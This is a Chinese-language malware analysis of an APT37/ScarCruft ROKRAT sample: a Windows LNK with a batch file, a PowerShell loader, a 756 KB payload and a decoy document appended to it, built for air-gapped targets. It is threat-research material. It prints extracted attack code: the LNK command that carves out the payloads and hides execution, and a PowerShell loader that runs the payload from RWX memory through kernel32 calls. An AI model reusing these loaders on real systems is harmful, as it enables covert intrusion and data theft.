# [sample] 朝鲜 APT37（ScarCruft）ROKRAT 2026-03 Air-Gapped 759KB 四段拼接多态 LNK（精准切片 .bat+.ps1+756KB .exe+诱饵文档实样）

* **攻击类型**：APT 定向渗透与物理隔离内网攻击（759.8 KB 四段尾部拼接多态 `.lnk` 与零外联内存 Shellcode/PE 加载）
* **活跃时间与地区**：2026-03-01 首次捕获 · 朝鲜侦察总局关联组织面向高安全等级与物理隔离（`Air-Gapped`）目标定向投递（原文未披露具体发案数或感染量）
* **涉事软件与样本**：伪装载体 Windows 快捷方式 `.lnk`（`778,120` 字节，约 `759.8 KB`，图标指向 `C:\Program Files\Windows NT\Accessories\wordpad.exe` 索引 `2`）；威胁组织 `APT37`（`ScarCruft` / `Reaper` / `ROKRAT`）；释放中间资产 `$env:public\find.bat`（`521` B）、`$env:public\search.dat`（`1,497` B）、`$env:public\viewer.dat`（`756,478` B，尾部载荷起始字节 `55 8b ec 83`）及掩护 OOXML 文档（`13,329` B，`PK\x03\x04` 压缩包头）；SHA-256 `c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5`；本地样本总库 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT37_(ScarCruft_ROKRAT)_c07e0f01e39a_c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5.zip` 与 `样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT37_(ScarCruft_ROKRAT)_c07e0f01e39ae746.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：U 盘摆渡或鱼叉投递巨型多态 LNK

* **行为序列与强迫交互**：
  1. 攻击者通过鱼叉邮件或 U 盘摆渡方式投递 `778,120` 字节的 `.lnk` 快捷方式文件，文件图标伪装为 `wordpad.exe` 文档图标（索引 `2`）。
  2. 全套二阶段批处理、内存加载器、主载荷与掩护文档均预先拼接于单个 `.lnk` 文件尾部，无需任何外部网络下载即可在物理隔离（Air-Gapped）环境中完整展开。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体诱饵邮件文本或界面文案。

#### 阶段 2：通配符动态探测 PowerShell 引擎并校验自体积

* **行为序列与强迫交互**：
  1. 目标用户双击 `.lnk` 后，`cmd.exe` 通过 `for /f` 循环执行 `dir C:\Windows\System32\WindowsPowerShell\v1.0\*owershell.exe /s /b | findstr /v /i "ise"`，以通配符和排除 `ISE` 的方式动态定位 `powershell.exe`，规避命令行字面量检测。
  2. 随后以 `-ExecutionPolicy Bypass -WindowStyle Hidden` 静默启动 PowerShell，在当前目录精确匹配体积为 `$targetSize = 778120` 的 `.lnk` 文件以锁定自身路径。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：尾部四段精准切片与掩护文档原地还原

* **行为序列与强迫交互**：
  1. PowerShell 按固定字节长度从文件尾部逆向切片提取四段独立载荷，全部写入公共目录 `C:\Users\Public\`：
     - 尾段 `521` 字节写入 `find.bat`（引导批处理）；
     - 倒数第二段 `1,497` 字节写入 `search.dat`（内存注入加载脚本）；
     - 倒数第三段 `756,478` 字节写入 `viewer.dat`（756 KB 主二进制载荷）；
     - 倒数第四段 `13,329` 字节以去掉 `.lnk` 的原文件名写入 `$env:public\<decoyFileName>`（实测为 OOXML `.docx` 文档结构）。
  2. 脚本立即调用 `Start-Process` 打开掩护文档转移受害者注意力，同时向 `find.bat` 追加指令：等待 5 秒后将掩护文档复制回当前目录并强制删除原始 `.lnk`（`del ... /f /q`），实现“点击后 `.lnk` 消失、真实文档原地出现”的无缝伪装。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：`P/Invoke` 内存申请执行 756 KB 主载荷

* **行为序列与强迫交互**：
  1. `find.bat` 探测 `SysWOW64` 或 `System32` 下的 `powershell.exe` 后，隐藏读取 `search.dat` 并通过 `[scriptblock]::Create()` 动态执行。
  2. `search.dat` 设置 `[Net.ServicePointManager]::SecurityProtocol` 为 `3072`（TLS 1.2），并通过 `Add-Type` 导入 `kernel32.dll` 的 `GlobalAlloc`、`VirtualProtect`（`0x40` 可读可写可执行 `PAGE_EXECUTE_READWRITE`）、`CreateThread` 与 `WaitForSingleObject`（超时 `500 * 1000` 毫秒）。
  3. 脚本将 `756,478` 字节的 `viewer.dat` 逐字节写入申请的 RWX 缓冲区并创建线程直接执行，完成 `ROKRAT` 或摆渡窃密后门在内存中的无文件驻留运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **四段尾部精准切片与自销毁替换逻辑（`LNK Arguments` 实样提取）**：

```powershell
/c for /f "tokens=*" %a in ('dir C:\Windows\System32\WindowsPowerShell\v1.0\*owershell.exe /s /b 2^>nul ^| findstr /v /i "ise"') do start /min "" "%a" -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$targetSize = 778120;$lnkFiles = Get-ChildItem -Path . -Filter *.lnk;...$targetLnk = $lnkFiles | Where-Object { $_.Length -eq $targetSize } | Select-Object -First 1;...$decoyFileName = $lnkFileName.replace('.lnk','');$size = (Get-Item $lnkPath).Length;$batSize = 521;$scriptSize = 1497;$exeSize = 756478;$decoySize = 13329;$batOffset = $size - $batSize;$scriptOffset = $batOffset - $scriptSize;$exeOffset = $scriptOffset - $exeSize;$decoyOffset = $exeOffset - $decoySize;...Start-Process $decoyPublicPath;Start-Sleep -Seconds 2;& $executePath;exit"
```

* **尾部批处理与内存加载器实样代码（直接自样本尾部偏移提取）**：
  * **`find.bat`（末尾 `521` 字节）**：

```bat
if exist "%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe" (
    set "PS_PATH=%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe"
) else if exist "%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe" (
    set "PS_PATH=%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe"
)
start /min "" "%PS_PATH%" -windowstyle hidden "& {$p=$env:public+'\search.dat'; $b=Get-Content -path $p -encoding byte; $s=[System.Text.Encoding]::UTF8.GetString($b); $sb=[scriptblock]::Create($s); & $sb}"
```

  * **`search.dat`（`1,497` 字节核心片段）**：

```powershell
$exePath = $env:public + '\' + 'viewer.dat'
$exeFile = Get-Content -path $exePath -encoding byte
[Net.ServicePointManager]::SecurityProtocol = [Enum]::ToObject([Net.SecurityProtocolType], 3072)
$k1123 = [System.Text.Encoding]::UTF8.GetString(34) + 'kernel32.dll' + [System.Text.Encoding]::UTF8.GetString(34)
$a90234s = '[DllImport(' + $k1123 + ')]public static extern IntPtr GlobalAlloc(uint b,uint c);'
...
$buffer = $b::GlobalAlloc(0x0040, $byteCount + 0x100)
$a90234sb::VirtualProtect($buffer, $byteCount + 0x100, 0x40, [ref]$old)
for ($i = 0; $i -lt $byteCount; $i++) {
    [System.Runtime.InteropServices.Marshal]::WriteByte($buffer, $i, $exeFile[$i])
}
$handle = $cake3sd23::CreateThread(0, 0, $buffer, 0, 0, 0)
$fried3sd23::WaitForSingleObject($handle, 500 * 1000)
```

* **静态与执行对抗特征**：
  * **单文件多段容器化（Polyglot）**：`13,329` 字节掩护文件头部确认为 `PK\x03\x04... [Content_Types].xml`（OOXML 文档），`756,478` 字节主载荷头部为 `55 8b ec 83`（x86 函数序言 `push ebp; mov ebp, esp`，纯位置无关二进制负载而非直接双击运行的 PE），全程不依赖远程下载即可完成展示与执行。
  * **通配符定位二进制与字符串拼接**：以 `*owershell.exe` 与 `findstr /v /i "ise"` 躲避 `powershell.exe` 静态字符串特征，并用 `[System.Text.Encoding]::UTF8.GetString(34)` 动态构造引号拼接 `kernel32.dll`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于 MalwareBazaar 捕获实样与本地静态取证整理）
* **真实下载样本**：
  * MalwareBazaar：`https://bazaar.abuse.ch/sample/c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5/`
  * 完整 SHA-256：`c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/APT37_(ScarCruft_ROKRAT)_c07e0f01e39a_c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/APT37_(ScarCruft_ROKRAT)_c07e0f01e39ae746.lnk`
  * 语料库离线归档路径：[c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/c07e0f01e39ae746/c07e0f01e39ae74667d3014904706b50effd1f3cb75e8130eb57729d38589ad5.lnk)
